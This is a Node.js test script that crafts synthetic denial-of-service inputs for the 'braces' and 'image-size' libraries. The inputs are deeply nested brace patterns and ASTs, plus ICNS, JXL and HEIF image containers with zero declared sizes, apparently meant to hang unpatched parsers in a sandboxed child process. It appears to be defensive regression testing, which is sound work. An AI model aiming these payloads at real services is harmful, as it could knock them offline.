'use strict';

// Synthetic inputs only. Run in a child process with a timeout: unpatched
// parsers may never return. No network, real certificates or user data.
const braces = require('braces');
const imageSize = require('image-size');

function box(name, payload = Buffer.alloc(0), declaredSize = payload.length + 8) {
  const result = Buffer.alloc(payload.length + 8);
  result.writeUInt32BE(declaredSize, 0);
  result.write(name, 4, 4, 'ascii');
  payload.copy(result, 8);
  return result;
}

function icns(entries) {
  const payload = Buffer.concat(entries);
  const header = Buffer.alloc(8);
  header.write('icns');
  header.writeUInt32BE(payload.length + 8, 4);
  return Buffer.concat([header, payload]);
}

function icon(name, size = 8) {
  const entry = Buffer.alloc(8);
  entry.write(name);
  entry.writeUInt32BE(size, 4);
  return entry;
}

function nestedAst(depth) {
  let ast = { type: 'text', value: 'x' };
  for (let i = 0; i < depth; i++) ast = { type: 'root', nodes: [ast] };
  return ast;
}

const attacks = {
  'braces.compile': () => braces.compile('{'.repeat(4000) + 'a,b' + '}'.repeat(4000)),
  'braces.expand': () => braces.expand('{'.repeat(4000) + 'x' + '}'.repeat(4000)),
  'braces.stringify': () => braces.stringify('{'.repeat(4000) + 'x' + '}'.repeat(4000)),
  'braces.parens': () => braces.compile('('.repeat(4000) + 'x' + ')'.repeat(4000)),
  'braces.ast.compile': () => braces.compile(nestedAst(10000)),
  'braces.ast.expand': () => braces.expand(nestedAst(10000)),
  'braces.ast.stringify': () => braces.stringify(nestedAst(10000)),
  'image.icns.zero': () => imageSize(icns([icon('ic07', 0)])),
  'image.icns.second-zero': () => imageSize(icns([icon('ic07'), icon('ic08', 0)])),
  'image.jxl.zero-partial': () => imageSize(Buffer.concat([
    box('JXL ', Buffer.from([13, 10, 135, 10])),
    box('ftyp', Buffer.from('jxl \x00\x00\x00\x00jxl ', 'binary')),
    box('jxlp', Buffer.alloc(4), 0),
  ])),
  'image.heif.zero-meta': () => imageSize(Buffer.concat([
    box('ftyp', Buffer.from('heic\x00\x00\x00\x00heic', 'binary')),
    box('meta', Buffer.alloc(4), 0),
  ])),
};

module.exports = { attacks, box, icns, icon, nestedAst };

if (require.main === module) {
  try {
    const value = attacks[process.argv[2]]();
    console.log(JSON.stringify({ outcome: 'returned', value }));
  } catch (error) {
    console.log(JSON.stringify({ outcome: 'rejected', name: error.name, message: error.message }));
  }
}
